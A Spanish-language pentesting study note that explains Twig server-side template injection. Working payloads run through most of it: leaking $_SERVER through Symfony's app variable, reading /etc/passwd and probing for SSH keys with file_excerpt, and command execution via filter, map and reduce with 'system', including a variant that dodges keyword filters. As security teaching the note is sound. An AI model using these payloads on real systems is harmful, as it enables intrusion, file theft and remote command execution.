---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Server-Side/SSTI
Descripción: "Por qué los filtros de array de Twig dan RCE, qué argumentos recibe cada callback según el código de CoreExtension y por qué Twig 4 mata el payload clásico"
Fecha de actualización: 2026-12-27
Nota previa: "[[02 - Explotación de SSTI - Jinja2]]"
Nota siguiente: "[[04 - Evasión de filtros y sandbox en SSTI]]"
Area: "[[SSTI.base|SSTI]]"
---

**Twig** es el motor de plantillas de PHP y el que usa `Symfony`. El recorrido mental es el de [[02 - Explotación de SSTI - Jinja2|Jinja2]] —fuga → lectura → RCE—, pero la mecánica es completamente distinta: <mark style="background: #ADCCFFA6;">Twig **no** expone el objeto de plantilla ni los globales del módulo, así que no hay cadena de atributos que recorrer</mark>. Lo que hay es un puñado de filtros que aceptan un *callable* de PHP, y ahí está todo el juego.

# Fuga de información: lo poco que Twig regala

Twig 2+ cerró el acceso al objeto `Environment`, así que la cosecha es magra. El keyword `_self` sigue devolviendo la plantilla actual:

```twig
{{ _self }}
```

Devuelve algo como `__TwigTemplate_a1b2c3...`, es decir, el **nombre de la clase compilada**. Sirve para dos cosas: confirmar que el motor es Twig y no Smarty, y ver si la app compila a disco con nombres predecibles.

En una app Symfony hay una fuente mucho mejor: la variable global `app` (un `AppVariable` que Symfony inyecta en todas las plantillas).

```twig
{{ app.request.server.all|join(',') }}
{{ app.token.user.roles|join(',') }}
```

<mark style="background: #FF5582A6;">`app.request.server` es `$_SERVER` entero</mark>: rutas absolutas del proyecto, `APP_SECRET` si está en el entorno, cabeceras internas del balanceador. Es el equivalente funcional al `{{ config.items() }}` de Flask, y casi nadie lo prueba porque las *cheat sheets* no lo listan.

# Lectura de ficheros: `file_excerpt`, y por qué `(1,-1)`

<mark style="background: #FFB8EBA6;">Twig no trae ninguna función de lectura de ficheros</mark>: lo que se usa es una que añade Symfony. Symfony sí añadía una, el filtro `file_excerpt` de su `CodeExtension`, y el payload que circula es siempre el mismo:

```twig
{{ "/etc/passwd"|file_excerpt(1,-1) }}
```

Los dos números no son mágicos. Esta es la firma real, de `src/Symfony/Bridge/Twig/Extension/CodeExtension.php` (rama 6.4):

```php
public function fileExcerpt(string $file, int $line, int $srcContext = 3): ?string
{
    if (!is_file($file) || !is_readable($file)) {
        return null;
    }
    $contents = file_get_contents($file);
    if (!str_contains($contents, '<?php') && !str_contains($contents, '<?=')) {
        $lines = explode("\n", htmlspecialchars($contents, ...));
        if (0 > $srcContext) {
            $srcContext = \count($lines);
        }
```

De ahí salen cuatro cosas que el payload a secas no te dice:

- **`-1` significa "el fichero entero"**. El filtro está pensado para mostrar 3 líneas de contexto alrededor de un error; `0 > $srcContext` convierte cualquier negativo en `count($lines)`. Por eso `(1,-1)` = desde la línea 1, todas las líneas.
- **`null` cuando el fichero no existe o no es legible.** <mark style="background: #FFB86CA6;">Eso es un oráculo de existencia gratis</mark>: `{{ "/home/deploy/.ssh/id_ed25519"|file_excerpt(1,1) }}` distingue "no está" de "está pero vacío" sin leer nada.
- **Los ficheros con `<?php` o `<?=` van por la otra rama**, la de `highlight_string`. El código PHP vuelve **coloreado con etiquetas HTML**, no en crudo: hay que limpiarlo antes de leerlo.
- **El resto pasa por `htmlspecialchars`.** Las comillas vuelven como `&quot;`, los `&` como `&amp;`. Si lees un `.env` o un YAML, decodifica antes de dar por buena una credencial.

> [!warning]+ En Symfony 7 este filtro ya no existe
> `CodeExtension.php` está en el Twig Bridge de 4.4, 5.4 y 6.4, y **no está en 7.0, 7.1, 7.2 ni 7.3** (la ruta devuelve 404 y el `twig.php` de `TwigBundle` 7.3 no lo registra). <mark style="background: #8000E1A6;">Contra una app Symfony 7, `file_excerpt` falla con "Unknown filter" y no es señal de filtrado</mark>: es que el filtro no está. Antes de perder tiempo, mira la versión en `app.request.server` o en la cabecera `X-Powered-By`.

Aun donde existe, `file_excerpt` venía del profiler: es de **entorno de desarrollo**, no de producción endurecida.

# RCE: la firma del callback manda

La vía real a ejecución es que varios filtros de array de Twig aceptan un *callable* de PHP. El payload canónico:

```twig
{{ ['id']|filter('system') }}
```

Pero <mark style="background: #ADCCFFA6;">«pasa `system` como callback» es media explicación</mark>. Lo que decide si funciona es **cuántos argumentos recibe el callback y en qué orden**, y eso está en `src/Extension/CoreExtension.php` de Twig 3.32.1:

| Filtro | Código real | Argumentos que recibe el callback |
| - | - | - |
| `filter` | `array_filter($array, $arrow, \ARRAY_FILTER_USE_BOTH)` | `(valor, clave)` |
| `map` | `$r[$k] = $arrow($v, $k)` | `(valor, clave)` |
| `reduce` | `$accumulator = $arrow($accumulator, $value, $key)` | `(acumulador, valor, clave)` |
| `sort` | `uasort($array, $arrow)` | `(a, b)` — dos elementos del array |

Con eso se entiende el comportamiento de cada uno sin probar a ciegas:

- **`filter` y `map` son equivalentes** para esto: ambos llaman `system('id', 0)`, con el comando en el primer argumento y la clave del array en el segundo. Como el array tiene un elemento, la clave siempre es `0`, que aterriza en el `&$result_code` de `system`.
- <mark style="background: #FF5582A6;">**`reduce` con un solo argumento NO ejecuta nada**</mark>. Pasa el **acumulador primero**, y el acumulador arranca a `null`: la llamada es `system(null, 'id', 0)`, con el comando en la posición equivocada. Las *cheat sheets* que lo listan junto a `map` están mal. Lo que sí funciona es meter el comando en el `initial`:

```twig
{{ ['x']|reduce('system', 'id') }}
```

  Ahí la llamada es `system('id', 'x', 0)` y el comando sí va primero. Es el truco útil cuando un filtro bloquea las palabras `filter` y `map` pero no `reduce`.

- **`sort` no sirve con un array de un elemento**: `uasort` no invoca el comparador si no hay nada que comparar. Con dos o más sí ejecuta, pero recibe dos elementos del array, no una clave.

> [!example]+ El bug suele estar en el envoltorio, no en Twig
> Dos CVEs con la misma forma, y las dos clasificadas **CWE-184 (*Incomplete List of Disallowed Inputs*)** en NVD: el CMS monta su propia lista negra de *callables* peligrosos y se deja casos fuera.
> - **Grav CMS < 1.7.42** — `CVE-2023-34252`, **CVSS 8.8**: la validación de `filterFilter` no cubría el caso de un *callable* que no es `Closure`, y Grav no activa la extensión Sandbox de Twig.
> - **Shopware 6 ≤ 6.4.20.0** — `CVE-2023-2017`, **CVSS 8.8**: la validación solo se ejecutaba cuando el argumento del filtro era un *string*.
>
> **Lección operativa**: si el objetivo es un CMS en PHP, busca su wrapper de Twig antes que los payloads genéricos. Es donde está el fallo.

## Twig 1.x: la vía `_self.env`

En Twig **1.x** el objeto `Environment` era alcanzable y daba una vía más directa:

```twig
{{ _self.env.registerUndefinedFilterCallback("system") }}{{ _self.env.getFilter("id") }}
```

Twig 2 cerró ese acceso. Encontrarlo hoy significa una app sin actualizar desde 2017 —lo que, por sí mismo, ya es un hallazgo para el informe—.

> [!danger]+ El payload clásico tiene fecha de caducidad: Twig 4
> La función que decide si un *callable* vale es `checkArrow`, y su historia marca tres épocas:
>
> ```php
> public static function checkArrow(bool $isSandboxed, $arrow, $thing, $type): void
> {
>     if ($arrow instanceof \Closure) { return; }
>     if ($isSandboxed) {
>         throw new RuntimeError(sprintf('The callable passed to the "%s" %s must be a Closure in sandbox mode.', $thing, $type));
>     }
>     trigger_deprecation('twig/twig', '3.15', 'Passing a callable that is not a PHP \Closure as an argument to the "%s" %s is deprecated.', $thing, $type);
> }
> ```
>
> 1. **Sandbox activo** → `RuntimeError` con el mensaje literal *"must be a Closure in sandbox mode"*. Si lo ves en la respuesta, hay sandbox y el bypass va por [[04 - Evasión de filtros y sandbox en SSTI|la nota 04]], no por otro filtro.
> 2. **Twig 3.15+** → sigue funcionando, pero emite un *deprecation*. En una app con el logger en modo debug, <mark style="background: #FFB8EBA6;">tu payload deja una línea en el log aunque el ataque no llegue a nada</mark>.
> 3. **Twig 4.0** → la firma pasa a `public static function filter($array, \Closure $arrow)`. El tipado de PHP rechaza el *string* `'system'` antes de cualquier comprobación de seguridad: `checkArrow` ya ni existe en el fichero. **El payload está muerto**, no filtrado. Twig 4.0.0-BETA3 salió el 2026-12-21, el mismo día que la 3.32.1 estable, así que en 2027 esto empieza a aparecer en producción.

# Qué llevarse

La sintaxis cambia, el método no: en un motor que no conoces, lee su documentación buscando **qué primitiva del lenguaje host deja alcanzar**. En Jinja2 son los atributos de los objetos Python; en Twig son los *callables* de cuatro filtros de array; en Freemarker es `freemarker.template.utility.Execute`. Y cuando tengas el candidato, <mark style="background: #8000E1A6;">lee el código del motor para saber qué argumentos recibe</mark> — es lo que separa «el payload no funciona» de «el payload necesita el comando en el `initial`».

> [!info]+ Fuentes
> - Código verificado el 2026-12-27: [`twigphp/Twig` — `src/Extension/CoreExtension.php`](https://github.com/twigphp/Twig/blob/3.x/src/Extension/CoreExtension.php) (`filter`, `map`, `reduce`, `sort`, `checkArrow`) · [`v4.0.0-BETA3`](https://github.com/twigphp/Twig/releases/tag/v4.0.0-BETA3) (tipado `\Closure`) · [`symfony/symfony` 6.4 — `CodeExtension.php`](https://github.com/symfony/symfony/blob/6.4/src/Symfony/Bridge/Twig/Extension/CodeExtension.php)
> - CVEs contra [NVD](https://nvd.nist.gov/): [CVE-2023-34252](https://nvd.nist.gov/vuln/detail/CVE-2023-34252) (Grav) · [CVE-2023-2017](https://nvd.nist.gov/vuln/detail/CVE-2023-2017) (Shopware, [advisory de STAR Labs](https://starlabs.sg/advisories/23/23-2017/))
> - [Twig — Sandbox extension](https://twig.symfony.com/doc/3.x/api.html#sandbox-extension) · [Symfony — Twig reference](https://symfony.com/doc/current/reference/twig_reference.html) · [PayloadsAllTheThings — SSTI (Twig)](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md#twig)

Tanto en Jinja2 como en Twig, en producción chocaremos con *sandboxes* y filtros de caracteres. Sortearlos es la [[04 - Evasión de filtros y sandbox en SSTI]].
